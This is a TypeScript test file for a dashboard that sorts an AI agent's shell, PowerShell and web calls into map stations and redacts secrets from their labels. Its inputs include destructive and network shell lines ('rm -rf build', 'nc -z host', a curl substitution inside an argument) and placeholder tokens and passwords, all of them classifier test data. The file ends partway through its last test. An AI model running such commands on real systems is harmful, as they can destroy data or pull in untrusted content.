// Tests ported from upstream lot-map 0.16.1 (MIT, Copyright (c) 2026 Aleksei Volodin): the ones that read the
// classifier, the shell reader, the labels, the drawing and the feed. Upstream's harness is replaced by node:test, and
// Claude Code's tool names are mapped to omp's by `classify` below. Cases that name a Claude-only tool were dropped.
import assert from 'node:assert/strict'
import { test } from 'node:test'
import { COLOR_NAMES, STATIONS, TRAIL_FADE_MS, TRAIL_HOLD_MS, classify as classifyOmp, clean, describeNow, drawMap, firstLine, foldRows, formatMs, formatTokens, keepNewest, memoryIds, nowParts, routeOf, setupFrom, shortModel } from '../map.ts'
import type { Setup } from '../map.ts'
import { classifyShell } from '../shell.ts'
import { charged, stepCosts } from '../cost.ts'
import { stringsFor } from '../text.ts'
import type { Board, Entry } from '../types.ts'

/** Upstream's calls, by Claude Code's names, read by omp's classifier. */
function classify(tool: string, input: Record<string, unknown>, setup: Setup) {
  const path = String(input.file_path ?? input.notebook_path ?? input.path ?? '')
  switch (tool) {
    case 'Bash':
      return classifyOmp('bash', input, setup, String(input.description ?? ''))
    case 'Read':
    case 'Write':
      return classifyOmp(tool.toLowerCase(), { path }, setup)
    case 'Edit':
      return classifyOmp('edit', { input: `[${path}#0000]` }, setup)
    case 'Grep':
    case 'Glob':
      return classifyOmp(tool.toLowerCase(), input, setup)
    case 'WebFetch':
      return classifyOmp('read', { path: String(input.url) }, setup)
    case 'WebSearch':
      return classifyOmp('web_search', input, setup)
    case 'Agent':
      return classifyOmp('task', input, setup, String(input.description ?? ''))
    case 'PowerShell':
      return classifyShell(String(input.command ?? ''), String(input.description ?? ''), setup, true)
    case 'Monitor':
      return { station: 'shell' as const, label: String(input.description ?? '') || classifyShell(String(input.command ?? ''), '', setup).label }
    default:
      return classifyOmp(tool, input, setup)
  }
}

type Expectation = { not: Expectation; toBe(v: unknown): void; toEqual(v: unknown): void; toBeUndefined(): void; toContain(v: unknown): void; toMatch(v: RegExp): void; toBeLessThan(v: number): void; toBeGreaterThanOrEqual(v: number): void; toMatchObject(v: object): void }
function expect(actual: any): Expectation {
  const make = (neg: boolean): Expectation => {
    const check = (ok: boolean, msg: string): void => assert.ok(neg ? !ok : ok, `${neg ? 'not ' : ''}${msg}`)
    return {
      get not() { return make(!neg) },
      toBe: v => check(Object.is(actual, v), `expected ${JSON.stringify(actual)} to be ${JSON.stringify(v)}`),
      toEqual: v => { let ok = true; try { assert.deepStrictEqual(actual, v) } catch { ok = false } check(ok, `expected ${JSON.stringify(actual)} to equal ${JSON.stringify(v)}`) },
      toBeUndefined: () => check(actual === undefined, `expected ${JSON.stringify(actual)} to be undefined`),
      toContain: v => check(actual.includes(v), `expected ${JSON.stringify(actual)} to contain ${JSON.stringify(v)}`),
      toMatch: v => check(v.test(actual), `expected ${JSON.stringify(actual)} to match ${v}`),
      toBeLessThan: v => check(actual < v, `expected ${actual} < ${v}`),
      toBeGreaterThanOrEqual: v => check(actual >= v, `expected ${actual} >= ${v}`),
      toMatchObject: v => { let ok = true; try { assert.deepStrictEqual(Object.fromEntries(Object.keys(v).map(k => [k, actual[k]])), v) } catch { ok = false } check(ok, `expected ${JSON.stringify(actual)} to match ${JSON.stringify(v)}`) },
    }
  }
  return make(false)
}
// The tests of cost print their figures. The types a mod is checked against have no console, so the tests name it.
declare const console: { log: (...args: unknown[]) => void }

const entry = (station: Entry['station'], startedAt: number, more: Partial<Entry> = {}): Entry => ({
  id: `${station}${startedAt}`,
  station,
  label: station,
  from: 'core',
  startedAt,
  endedAt: startedAt + 10,
  status: 'ok',
  ...more,
})

// Someone's own setup as it stands in settings: Russian labels and a memory of their own.
const OWN = {
  language: 'ru',
  coreName: 'ДОМ',
  memoryServers: ['recall'],
  memoryCommands: ['recall', 'check_recall'],
  memorySubcommands: ['add', 'memory'],
  memoryPaths: ['/.recall/'],
  memoryLabels: ['search=поиск', 'get_note=чтение записи'],
  hookRecords: true,
} as const
const SETUP = setupFrom(OWN)
const STRANGER = setupFrom({ language: 'en', coreName: 'OMP', memoryServers: ['memory'], hookRecords: false })

test('a command behind a wrapper is read as the command it runs', () => {
  const at = (command: string) => classify('Bash', { command }, STRANGER).station
  for (const command of [
    'sudo curl https://x.y',
    'sudo -u deploy curl https://x.y',
    'cat urls | xargs curl',
    'cat urls | xargs -n 1 -P 4 curl -s',
    'env A=1 curl x',
    'timeout 5 curl x',
    'timeout -s KILL 5 curl x',
    'time curl x',
    'nohup wget x',
    'sudo env A=1 nice -n 5 curl x',
    'git -C dir push',
    'git -c http.proxy=p --git-dir=.git fetch',
    'python -m pip install x',
    'python3.12 -m pip install x',
    'uv pip install x',
    'uv add x',
    'pipx install x',
    'poetry install',
    'npx -y create-foo',
    'pnpm dlx foo',
    'docker compose pull',
    'docker --context prod compose -f a.yml pull',
    'go get x',
    'go mod download',
    'apt-get install x',
    'sudo apt install x',
    'find . -exec curl {} \;',
    'find . -name "*.url" -exec sudo curl {} +',
  ]) expect(`${at(command)} ${command}`).toBe(`web ${command}`)

  for (const command of [
    'sudo cat /etc/hosts',
    'find . -name "*.tmp" -exec rm {} \;',
    'find . -type f | xargs grep x',
    'rm -rf build',
    'rmdir build',
    'env A=1 ls',
  ]) expect(`${at(command)} ${command}`).toBe(`files ${command}`)

  for (const command of [
    'find . -exec make {} \;',
    'sudo make install',
    'command -v curl',
    'git -C dir status',
    'python -m http.server',
    'docker compose up',
    'go build ./...',
    'xargs',
    'timeout 5',
  ]) expect(`${at(command)} ${command}`).toBe(`shell ${command}`)

  // The label is still the first word of the line, never one found further in.
  expect(classify('Bash', { command: 'sudo --preserve-env=HOME -u bob curl x' }, STRANGER).label).toBe('sudo')
  // A memory command behind a wrapper is the memory command.
  expect(classify('Bash', { command: 'timeout 30 recall memory journal' }, SETUP)).toEqual({ station: 'memory', label: 'memory' })
})


test('an MCP name with doubled underscores reads with single spaces', () => {
  expect(classify('mcp__my__server__tool', {}, STRANGER).label).toBe('my: server tool')
})


test('serverStations ignores an entry whose station is unknown, or is memory, the model or hooks', () => {
  const odd = setupFrom({ serverStations: ['a=nowhere', 'b=memory', 'c=model', 'd=hooks', 'e=', '=files', 'no-equals', 'f=files'] })
  expect([...odd.serverStations]).toEqual([['f', 'files']])
  expect(classify('mcp__a__x', {}, odd).station).toBe('web')
  expect(classify('mcp__b__x', {}, odd).station).toBe('web')
  expect(setupFrom({}).serverStations.size).toBe(0)
  expect(setupFrom({ serverStations: 7 }).serverStations.size).toBe(0)
})


test('a line that runs a placed command and another command that reaches the network goes to Network', () => {
  const setup = setupFrom({ commandStations: ['agent-dispatch=agents', 'gh=agents'] })
  const at = (command: string) => classify('Bash', { command }, setup).station
  expect(at('agent-dispatch status && curl https://example.com/x')).toBe('web')
  expect(at('agent-dispatch status; npm install left-pad')).toBe('web')
  // Also where the other command sits in brackets, which the search for the network reads on its own.
  expect(at('agent-dispatch submit --order "$(curl -s https://example.com/order.md)"')).toBe('web')
  // A placed command that reaches the network by its own name stays where it was put, alone or beside another placed one.
  expect(at('gh pr list')).toBe('agents')
  expect(at('agent-dispatch status && gh pr list')).toBe('agents')
  expect(at('echo "$(gh pr list)" && agent-dispatch status')).toBe('agents')
  // A line with nothing else that reaches the network stays as well.
  expect(at('agent-dispatch status && ls')).toBe('agents')
})


test('commandStations ignores an entry whose station is unknown, or is memory, the model or hooks', () => {
  const odd = setupFrom({ commandStations: ['a=nowhere', 'b=memory', 'c=model', 'd=hooks', 'e=', '=files', 'no-equals', 'f=files'] })
  expect([...odd.commandStations]).toEqual([['f', 'files']])
  expect(classify('Bash', { command: 'a run' }, odd).station).toBe('shell')
  expect(classify('Bash', { command: 'f run' }, odd).station).toBe('files')
  expect(setupFrom({}).commandStations.size).toBe(0)
  expect(setupFrom({ commandStations: 7 }).commandStations.size).toBe(0)
  // A string works as well as a list.
  expect([...setupFrom({ commandStations: 'one=agents, two = you' }).commandStations]).toEqual([['one', 'agents'], ['two', 'you']])
})


test('a command named in memoryCommands and in commandStations goes to Memory', () => {
  const both = setupFrom({ memoryCommands: ['recall'], commandStations: ['recall=files', 'deploy=agents'] })
  expect(classify('Bash', { command: 'recall search notes' }, both).station).toBe('memory')
  // Memory is asked first for the whole line, so it wins when the line runs both.
  expect(classify('Bash', { command: 'deploy now && recall add note' }, both).station).toBe('memory')
  expect(classify('Bash', { command: 'deploy now' }, both).station).toBe('agents')
})


test('a server named in memoryServers and in serverStations goes to Memory', () => {
  const both = setupFrom({ memoryServers: ['recall'], serverStations: ['recall=files'] })
  expect(classify('mcp__recall__search', {}, both)).toEqual({ station: 'memory', label: 'search' })
})


test('a password never reaches a label, even with a slash, a question mark or a hash in it', () => {
  const label = (url: string) => classify('WebFetch', { url }, SETUP).label
  // The mark that cuts a password short may as well begin a path or a query with an `@` in it: neither reading is shown.
  expect(label('https://user:pa/ss@host.com/x')).toBe('https')
  expect(label('https://user:pa?ss@host.com')).toBe('https')
  expect(label('https://user:p#w@host.com')).toBe('https')
  expect(label('https://u:p%40ss@h.com')).toBe('h.com')
  // An address omp does not read as one (a database's) shows the tool's name, not a part of the address.
  expect(label('postgres://admin:hunter2@db.internal:5432/prod')).toBe('read')
  // A number after the colon may be a port or a password: neither reading is shown.
  expect(label('https://user:12345/x@host.com')).toBe('https')
  expect(label('https://host.com:8080/x?mail=a@b.com')).toBe('https')
  expect(label('https://host.com/x?mail=a@b.com')).toBe('host.com')
  expect(label('https://[::1]:8080/x')).toBe('[::1]:8080')
  expect(label('https://[::1]/x?tok=@secret')).toBe('[::1]')
  expect(label('https://[::1]/x?mail=a@b.com')).toBe('[::1]')
  expect(label('https://[::1]:8080/x?mail=a@b.com')).toBe('[::1]:8080')
  expect(label('https://[u:pa/ss@host.com/x')).toBe('https')
  expect(label('https://пример.рф/x')).toBe('пример.рф')
  expect(label('https://bad host/x')).toBe('https')
})


test('a memory command shows a word after it only when that word is a listed subcommand', () => {
  const label = (command: string) => classify('Bash', { command }, SETUP).label
  expect(label('recall add private words')).toBe('add')
  expect(label('recall hello world')).toBe('recall')
  expect(label('recall search private')).toBe('recall')
  expect(classify('mcp__recall__get_note', { id: 'note-7' }, SETUP).label).toBe('чтение записи #note-7')
  expect(classify('mcp__recall__get_note', { id: 'private words under id' }, SETUP).label).toBe('чтение записи')
})


test('a memory command is matched by its whole name, not by how any name starts', () => {
  const short = setupFrom({ memoryCommands: ['m', 'recall'] })
  const at = (command: string) => classify('Bash', { command }, short).station
  expect(at('mv a b')).toBe('files')
  expect(at('mkdir x')).toBe('files')
  expect(at('make all')).toBe('shell')
  expect(at('recallable --now')).toBe('shell')
  expect(at('m note')).toBe('memory')
  expect(at('recall-sync.py --apply')).toBe('memory')
  expect(at('python3 scripts/recall_check.py')).toBe('memory')
})


test('commands that reach the network light Network, also from inside another command', () => {
  const at = (command: string) => classify('Bash', { command }, SETUP).station
  expect(at('rsync -a a/ host:b/')).toBe('web')
  expect(at('nc -z host 80')).toBe('web')
  expect(at('npm install')).toBe('web')
  expect(at('npm test')).toBe('shell')
  expect(at('docker pull image')).toBe('web')
  expect(at('docker ps')).toBe('shell')
  expect(at('cat $(curl -s https://a.b/list)')).toBe('web')
  expect(at('cat `curl -s https://a.b/list`')).toBe('web')
  expect(at('cat "$(dirname x)/a"')).toBe('files')
})


test('a time never shows a part as large as the next unit: no `1000 ms`, `60.0 s` or `1 min 60 s`', () => {
  const t = stringsFor('en')
  expect(formatMs(999.6, t)).toBe('1.0 s')
  expect(formatMs(59_940, t)).toBe('59.9 s')
  expect(formatMs(59_960, t)).toBe('1 min 0 s')
  expect(formatMs(89_400, t)).toBe('1 min 29 s')
  expect(formatMs(119_500, t)).toBe('2 min 0 s')
  expect(formatMs(3_599_400, t)).toBe('59 min 59 s')
})


test('from an hour on a time reads in hours and whole minutes, in every language, and no part reaches the next unit', () => {
  const t = stringsFor('en')
  expect(formatMs(3_599_999, t)).toBe('1 h 0 min')
  expect(formatMs(3_600_000, t)).toBe('1 h 0 min')
  expect(formatMs(3_629_000, t)).toBe('1 h 0 min')
  expect(formatMs(3_630_000, t)).toBe('1 h 1 min')
  expect(formatMs(3_900_000, t)).toBe('1 h 5 min')
  expect(formatMs(7_199_000, t)).toBe('2 h 0 min')
  expect(formatMs(86_400_000, t)).toBe('24 h 0 min')
  expect(formatMs(3_900_000, stringsFor('ru'))).toBe('1 ч 5 мин')
  expect(formatMs(3_900_000, stringsFor('de'))).toBe('1 Std. 5 Min.')
  for (const language of ['en', 'ru', 'es', 'fr', 'de', 'it', 'pt', 'pt-BR'] as const) {
    // Every minute of two days: the minutes never read 60, and the unit before them is never `min` with seconds after.
    for (let minute = 60; minute <= 2880; minute++) {
      const written = formatMs(minute * 60_000 + 29_000, stringsFor(language))
      const [hours, minutes] = written.match(/\d+/g)!.map(Number)
      expect(hours).toBe(Math.floor(minute / 60))
      expect(minutes).toBe(minute % 60)
    }
  }
})


test('hook helpers', () => {
  expect(memoryIds('• [#1971 excerpt] and [now #45] and [todo #3] and [#1971 again]')).toEqual(['1971', '45', '3'])
  expect(firstLine('\nBlocked by x: rule.\nCommand: secret')).toBe('Blocked by x: rule.')
  expect(formatMs(1500, stringsFor('en'))).toBe('1.5 s')
  expect(formatMs(1500, stringsFor('ru'))).toBe('1.5 с')
  expect(formatMs(1500, stringsFor('de'))).toBe('1,5 s')
  expect(stringsFor('en').records(1, '#7')).toBe('1 record: #7')
  expect(stringsFor('en').stations.web).toBe('Network')
})

const LANGUAGES = ['en', 'ru', 'es', 'fr', 'de', 'it', 'pt', 'pt-BR', 'vi'] as const


test('every language has every word, in a table of its own', () => {
  const en = stringsFor('en')
  for (const language of LANGUAGES) {
    const t = stringsFor(language)
    expect(Object.keys(t).sort()).toEqual(Object.keys(en).sort())
    expect(Object.keys(t.stations).sort()).toEqual(Object.keys(en.stations).sort())
    expect(Object.values(t.stations).every(name => name !== '')).toBe(true)
  }
  expect(new Set(LANGUAGES.map(language => stringsFor(language).title)).size).toBe(LANGUAGES.length)
  expect(stringsFor('constructor').title).toBe(en.title)
})


test('paneBackground is the theme\'s unless it is transparent or a colour', () => {
  expect(setupFrom({}).paneBackground).toBe('theme')
  expect(setupFrom({ paneBackground: 'transparent' }).paneBackground).toBe('transparent')
  expect(setupFrom({ paneBackground: ' Transparent ' }).paneBackground).toBe('transparent')
  expect(setupFrom({ paneBackground: '#0A0F1A' }).paneBackground).toBe('#0a0f1a')
  expect(setupFrom({ paneBackground: '#abc' }).paneBackground).toBe('#aabbcc')
  for (const odd of ['clear', 'red', '#12345', 'rgb(1,2,3)', '', 7, true]) expect(setupFrom({ paneBackground: odd }).paneBackground).toBe('theme')
})


test('options that make no sense count as not set', () => {
  const odd = setupFrom({ language: 'xx', coreName: '   ', memoryServers: 7, memoryLabels: ['no-equals', '=x', 'y='], hookRecords: 'yes' })
  expect(odd.t.idle).toBe(stringsFor('en').idle)
  expect(odd.core).toBe('OMP')
  expect(odd.memoryServers.size).toBe(0)
  expect(odd.memoryLabels.size).toBe(0)
  expect(odd.hookRecords).toBe(false)
})


test('a long name shrinks inside the core and cannot break the drawing', () => {
  const svg = (name: string) => drawMap({ entries: [], counts: {} }, 1000, setupFrom({ coreName: name }))
  expect(svg('A<B&"C"DEFGHIJK')).toContain('A&lt;B&amp;&quot;C&quot;DEF<')
  expect(svg('ABC')).toContain('font-size="17" letter-spacing="2.5"')
  expect(svg('CLAUDE')).toContain('font-size="13.8"')
  expect(svg('')).toContain('<g transform="translate(')
})


test('what is remembered between two events is held to a count, the oldest dropped first', () => {
  // A refusal waits for its call, a subagent's name for its steps: either may never come, and neither may stay for good.
  const refused = new Set<string>()
  for (let i = 0; i < 100; i++) {
    refused.add(`call-${i}`)
    keepNewest(refused, 64)
  }
  expect(refused.size).toBe(64)
  expect(refused.has('call-35')).toBe(false)
  expect(refused.has('call-36')).toBe(true)
  expect(refused.has('call-99')).toBe(true)
  const crew = new Map([['a', 'one'], ['b', 'two'], ['c', 'three']])
  keepNewest(crew, 2)
  expect([...crew.keys()]).toEqual(['b', 'c'])
  // Under the count nothing goes.
  keepNewest(crew, 2)
  expect(crew.size).toBe(2)
})


test('the route is the main loop\'s stations in order, repeats and model steps left out', () => {
  const entries = [
    entry('you', 1, { from: 'inbound' }),
    entry('model', 2),
    entry('memory', 3),
    entry('memory', 4),
    entry('model', 5),
    entry('files', 6),
    entry('shell', 7, { from: 'agents', agentId: 'a1' }),
    entry('shell', 8),
  ]
  expect(routeOf(entries).map(stop => stop.station)).toEqual(['you', 'memory', 'files', 'shell'])
  expect(routeOf(entries)[1]?.at).toBe(4)
  expect(routeOf(entries, 2).map(stop => stop.station)).toEqual(['files', 'shell'])

  const svg = drawMap({ entries, counts: {} }, 5000, STRANGER)
  expect(svg.split('<path d="M').length - 1).toBe(3)
  expect(svg).toContain('stroke-dashoffset')
})


test('finished calls in a row at one station fold into one row, anything else stands alone', () => {
  const rows = foldRows([
    entry('files', 1),
    entry('files', 20),
    entry('files', 40),
    entry('shell', 60, { status: 'err' }),
    entry('shell', 80, { status: 'err' }),
    entry('model', 100, { mark: 'switch' }),
    entry('files', 120, { status: 'run', endedAt: undefined }),
    entry('files', 140),
  ])
  expect(rows.map(row => `${row.entry.station} ${row.times} ${row.tookMs}`)).toEqual([
    'files 1 10',
    'files 1 0',
    'model 1 10',
    'shell 1 10',
    'shell 1 10',
    'files 3 30',
  ])
  expect(foldRows(Array.from({ length: 40 }, (_, i) => entry(i % 2 ? 'files' : 'shell', i * 20))).length).toBe(16)
})


test('a spoke wears in with use and memory has a colour of its own', () => {
  const quiet = drawMap({ entries: [], counts: {} }, 1000, STRANGER)
  const busy = drawMap({ entries: [], counts: { files: 200, memory: 9 }, pushed: 4 }, 1000, STRANGER)
  expect(quiet).not.toContain('stroke-width="3.6"')
  expect(busy).toContain('stroke-width="3.6"')
  expect(busy).toContain('>5 <tspan fill="#62c7ba">↓4</tspan>')
  expect(drawMap({ entries: [], counts: { memory: 4 }, pushed: 4 }, 1000, STRANGER)).toContain('><tspan fill="#62c7ba">↓4</tspan>')
})


test('the ring can be turned so that the person is at the bottom and the network at the top', () => {
  const heightOf = (svg: string, name: string): number => Number(new RegExp(`y="([\\d.]+)"[^>]*>${name}<`).exec(svg)?.[1])
  const board: Board = { entries: [], counts: {} }
  const usual = drawMap(board, 1000, setupFrom({ theme: 'dark' }))
  const turned = drawMap(board, 1000, setupFrom({ theme: 'dark', layout: 'you-bottom' }))
  expect(heightOf(usual, 'You')).toBeLessThan(heightOf(usual, 'Network'))
  expect(heightOf(turned, 'You')).toBe(heightOf(usual, 'Network'))
  expect(heightOf(turned, 'Network')).toBe(heightOf(usual, 'You'))
  expect(heightOf(turned, 'Browser')).toBe(heightOf(usual, 'Model'))
  // A turned map does not leak into the next one drawn, and nonsense counts as not set.
  expect(drawMap(board, 1000, setupFrom({ theme: 'dark' }))).toBe(usual)
  expect(drawMap(board, 1000, setupFrom({ theme: 'dark', layout: 'sideways' }))).toBe(usual)
})


test('the map paints its ground unless told to leave the surface showing', () => {
  const board = { entries: [], counts: {} } as never
  const ground = /<rect width="460" height="430" rx="12"/
  expect(drawMap(board, 0, SETUP)).toMatch(ground)
  expect(drawMap(board, 0, setupFrom({ ...OWN, background: 'clear' }))).toMatch(ground)
  const bare = drawMap(board, 0, setupFrom({ ...OWN, background: 'transparent' }))
  expect(bare).not.toMatch(ground)
  expect(bare).toContain('ДОМ')
  // The setting does not leak into the next drawing.
  expect(drawMap(board, 0, SETUP)).toMatch(ground)
})


test('with no description a shell line is named by its command and by nothing it sets, sends or keeps', () => {
  const SECRET = 'SECRET123'
  const read = (tool: string, command: string) => classify(tool, { command }, STRANGER)
  // PowerShell: what is kept in a variable is a value, and the command is the next one.
  expect(read('PowerShell', `$token = "ghp_${SECRET}"; Invoke-RestMethod https://api.github.com`)).toEqual({ station: 'web', label: 'Invoke-RestMethod' })
  expect(read('PowerShell', `$env:API_KEY="sk-${SECRET}"; python app.py`)).toEqual({ station: 'shell', label: 'python' })
  expect(read('PowerShell', `$headers = @{Authorization="Bearer ${SECRET}"}; irm https://x.io -Headers $headers`)).toEqual({ station: 'web', label: 'irm' })
  expect(read('PowerShell', `$body = '{"password":"${SECRET}"}'; irm https://x.io -Body $body`)).toEqual({ station: 'web', label: 'irm' })
  expect(read('PowerShell', `$n += "${SECRET}"; Get-Content f.txt`)).toEqual({ station: 'files', label: 'Get-Content' })
  expect(read('PowerShell', `"${SECRET}" | Set-Content key.txt`).label).toBe('shell')
  expect(read('PowerShell', `$token = "${SECRET}"`).label).toBe('shell')
  expect(read('PowerShell', `[Environment]::SetEnvironmentVariable("K", "${SECRET}")`).label).toBe('shell')
  // A result kept in a variable is still the command's, and a quoted path run with `&` is still its program.
  expect(read('PowerShell', '$r = Invoke-RestMethod https://x.io')).toEqual({ station: 'web', label: 'Invoke-RestMethod' })
  expect(read('PowerShell', '$text = Get-Content notes.txt')).toEqual({ station: 'files', label: 'Get-Content' })
  expect(read('PowerShell', '& "C:\\Program Files\\Git\\cmd\\git.exe" push origin main')).toEqual({ station: 'web', label: 'git' })
  expect(read('PowerShell', '(Get-Content notes.txt | Select-String todo)')).toEqual({ station: 'files', label: 'Get-Content' })
  expect(read('PowerShell', '(make | Select-String error)').station).toBe('shell')
  // A quoted word with no `&` gives no name, and what stands behind it is read all the same.
  expect(read('PowerShell', '"C:\\Program Files\\Git\\cmd\\git.exe" push origin main')).toEqual({ station: 'web', label: 'shell' })
  // The shell: a text sent in, an output sent away and an array's element set are no command.
  expect(read('Bash', `<<<"ghp_${SECRET}" gh auth login --with-token`)).toEqual({ station: 'web', label: 'gh' })
  expect(read('Bash', `<<< "ghp_${SECRET}" gh auth login --with-token`)).toEqual({ station: 'web', label: 'gh' })
  expect(read('Bash', `TOKEN[0]=${SECRET} make deploy`)).toEqual({ station: 'shell', label: 'make' })
  // A script of the person's own is no command the mod knows: it runs, and the label is the word shell.
  expect(read('Bash', `TOKEN[0]=${SECRET} ./deploy.sh`)).toEqual({ station: 'shell', label: 'shell' })
  expect(read('Bash', `TOKEN=${SECRET} KEYS[a]=${SECRET} 2>/dev/null make deploy`)).toEqual({ station: 'shell', label: 'make' })
  expect(read('Bash', '2>/dev/null curl https://x.io')).toEqual({ station: 'web', label: 'curl' })
  expect(read('Bash', '2> /dev/null >out.txt cat f.txt')).toEqual({ station: 'files', label: 'cat' })
  expect(read('Bash', `TOKEN=${SECRET}`).label).toBe('shell')
  // Whatever stands first, a label that is not shaped like a name is not shown.
  for (const command of [`{"password":"${SECRET}"}`, `@${SECRET}`, `a=${SECRET}=b x`, `https://user:${SECRET}@a.b/x?q=1`, `[ -f ${SECRET} ] && ls`, `${SECRET}=1`, `$(${SECRET})`]) {
    for (const tool of ['Bash', 'PowerShell']) expect(`${tool}: ${read(tool, command).label}`).not.toContain(SECRET)
  }
})


test('a quoted path with a space is one command, and a Windows program is read whatever its capitals', () => {
  const at = (command: string) => classify('Bash', { command }, SETUP).station
  const label = (command: string) => classify('Bash', { command }, SETUP).label
  expect(at('"C:\\Program Files\\Git\\cmd\\git.exe" push origin main')).toBe('web')
  expect(label('"C:\\Program Files\\Git\\cmd\\git.exe" status')).toBe('git')
  expect(at("'/Applications/My Tools/bin/curl' -s https://a.b/x")).toBe('web')
  expect(at('C:\\tools\\CURL.EXE -s https://a.b/x')).toBe('web')
  expect(at('npm.cmd install')).toBe('web')
  expect(at('NPM.CMD test')).toBe('shell')
  // Without a Windows ending a name keeps its case: on other systems `Curl` is another program.
  expect(at('Curl -s https://a.b/x')).toBe('shell')
  // A quote left open does not swallow the line into nothing.
  expect(label('grep "unfinished x.txt')).toBe('grep')
  expect(at('cat "my notes.txt" | grep "two words"')).toBe('files')
})


test('the PowerShell tool is read like the shell: its description as the label, its commands by their own names', () => {
  const ps = (command: string, description = '') => classify('PowerShell', { command, description }, SETUP)
  expect(ps('Get-Content C:\\Users\\a\\private\\notes.txt', 'Read the notes').label).toBe('Read the notes')
  expect(ps('Get-Content C:\\Users\\a\\private\\notes.txt').label).toBe('Get-Content')
  expect(ps('Get-Content notes.txt | Select-String todo').station).toBe('files')
  expect(ps('get-childitem -Recurse | Where-Object { $_.Length -gt 1kb } | Sort-Object Length').station).toBe('files')
  expect(ps('$text = Get-Content notes.txt; Write-Host done').station).toBe('files')
  expect(ps('Get-Content C:\\Users\\a\\.recall\\n.md').station).toBe('memory')
  expect(ps('Invoke-WebRequest https://a.b/x -OutFile x.zip').station).toBe('web')
  expect(ps('IRM https://a.b/x').station).toBe('web')
  expect(ps('& "C:\\Program Files\\Git\\cmd\\git.exe" push origin main').station).toBe('web')
  expect(ps('git status').station).toBe('shell')
  expect(ps('Get-Process | Stop-Process').station).toBe('shell')
  expect(ps('recall add private words').label).toBe('add')
  expect(ps('Invoke-WebRequest https://user:private@a.b/secret?x=1').label).toBe('Invoke-WebRequest')
  // The same names mean nothing to the Bash tool.
  expect(classify('Bash', { command: 'Get-Content notes.txt' }, SETUP).station).toBe('shell')
})


test('the route is soft on a light surface and each leg fades by itself after a while', () => {
  const walk = [entry('you', 1000, { from: 'inbound' }), entry('memory', 2000), entry('files', 3000), entry('shell', 4000)]
  const legs = (svg: string) => svg.split('<path d="M').length - 1
  const fresh = 5000

  // Three legs, each carrying the animation that takes it away: it starts when the hold is over.
  const dark = drawMap({ entries: walk, counts: {} }, fresh, setupFrom({ theme: 'dark' }))
  expect(legs(dark)).toBe(3)
  expect(dark.split('attributeName="opacity" values="').length - 1).toBeGreaterThanOrEqual(3)
  expect(dark).toContain(`begin="${((TRAIL_HOLD_MS - (fresh - 4000)) / 1000).toFixed(3)}s" dur="${(TRAIL_FADE_MS / 1000).toFixed(3)}s"`)
  expect(dark).toContain('stroke="#ebe6dd"')

  // On a light surface the route is a grey of its own, not the ink of the words.
  const light = drawMap({ entries: walk, counts: {} }, fresh, setupFrom({ theme: 'light' }))
  expect(light).toContain('stroke="#9c978b"')
  expect(light).not.toMatch(/<path d="M[^>]*stroke="#1f2228"[^>]*stroke-linecap="round" opacity=/)
  // Left to itself the map repaints the route with the rest.
  expect(drawMap({ entries: walk, counts: {} }, fresh, STRANGER)).toContain('[stroke="#ebe6dd"]{stroke:#9c978b}')

  // A leg in the middle of its fading starts the animation in the past, so it is drawn part-way gone.
  // The two older legs are gone by then; the newest has a second left.
  const almost = 3000 + TRAIL_HOLD_MS + TRAIL_FADE_MS
  const fading = drawMap({ entries: walk, counts: {} }, almost, setupFrom({ theme: 'dark' }))
  expect(legs(fading)).toBe(1)
  expect(fading).toContain(`begin="${((TRAIL_HOLD_MS - (almost - 4000)) / 1000).toFixed(3)}s"`)

  // After the hold and the fade nothing of the route is left; the spokes still say where the work went.
  const later = drawMap({ entries: walk, counts: { shell: 1 } }, 4000 + TRAIL_HOLD_MS + TRAIL_FADE_MS, setupFrom({ theme: 'dark' }))
  expect(legs(later)).toBe(0)
  expect(later).not.toContain('stroke="#ebe6dd"')
})


test('with subagentNames the steps of two subagents keep a row each, and without it they fold as before', () => {
  const steps = [entry('model', 1, { from: 'agents', agentId: 'a1' }), entry('model', 2, { from: 'agents', agentId: 'a2' }), entry('model', 3, { from: 'agents', agentId: 'a2' })]
  expect(foldRows(steps).map(r => r.times)).toEqual([3])
  expect(foldRows(steps, 16, true).map(r => [r.entry.agentId, r.times])).toEqual([
    ['a2', 2],
    ['a1', 1],
  ])
})


test('a call still running stays in the list however many rows came after it, as the last row, and leaves when it ends', () => {
  // Stations alternate so that nothing folds: every entry is a row of its own.
  const after = Array.from({ length: 20 }, (_, i) => entry(i % 2 === 0 ? 'files' : 'shell', 100 + i))
  const running = entry('shell', 1, { status: 'run', endedAt: undefined, task: 'b1', label: 'Run the long build' })
  const rows = foldRows([entry('files', 0), running, ...after])
  expect(rows.length).toBe(16)
  expect(rows[15]?.entry.label).toBe('Run the long build')
  // The fifteen above it are the newest, in order.
  expect(rows.slice(0, 15).map(r => r.entry.startedAt)).toEqual(Array.from({ length: 15 }, (_, i) => 119 - i))

  // Two of them: both stay, the newer above the older.
  const second = entry('agents', 2, { status: 'run', endedAt: undefined, label: 'Read the docs' })
  expect(foldRows([running, second, ...after]).slice(14).map(r => r.entry.label)).toEqual(['Read the docs', 'Run the long build'])

  // Ended, it is a row like any other and goes with the rest.
  const ended = { ...running, status: 'ok' as const, endedAt: 50 }
  expect(foldRows([ended, ...after]).some(r => r.entry.label === 'Run the long build')).toBe(false)
})


test('the last row of a full list folds only what stood next to it, not the same station further back', () => {
  // Model and shell in turn, forty of them: the sixteenth row is one call, with nothing of the older ones in it.
  const turns = Array.from({ length: 40 }, (_, i) => entry(i % 2 === 0 ? 'model' : 'shell', i))
  const rows = foldRows(turns)
  expect(rows.length).toBe(16)
  expect(rows.map(r => r.times)).toEqual(Array.from({ length: 16 }, () => 1))
  // What does stand next to it still folds in.
  const tail = [entry('model', 0), entry('model', 1), ...Array.from({ length: 15 }, (_, i) => entry(i % 2 === 0 ? 'shell' : 'files', 10 + i))]
  expect(foldRows([entry('shell', -1), ...tail])[15]?.times).toBe(2)
})


test('thirty background tasks still running take half the list, the last of them standing for the rest, and the newest calls keep the other half', () => {
  const tasks = Array.from({ length: 30 }, (_, i) => entry('agents', i, { status: 'run', endedAt: undefined, task: `b${i}`, label: `task ${i}` }))
  const after = Array.from({ length: 20 }, (_, i) => entry(i % 2 === 0 ? 'files' : 'shell', 100 + i))
  const rows = foldRows([...tasks, ...after])
  expect(rows.length).toBe(16)
  // The newest eight calls, then the newest eight of the tasks; the eighth stands for the twenty-two older ones.
  expect(rows.slice(0, 8).map(r => r.entry.startedAt)).toEqual([119, 118, 117, 116, 115, 114, 113, 112])
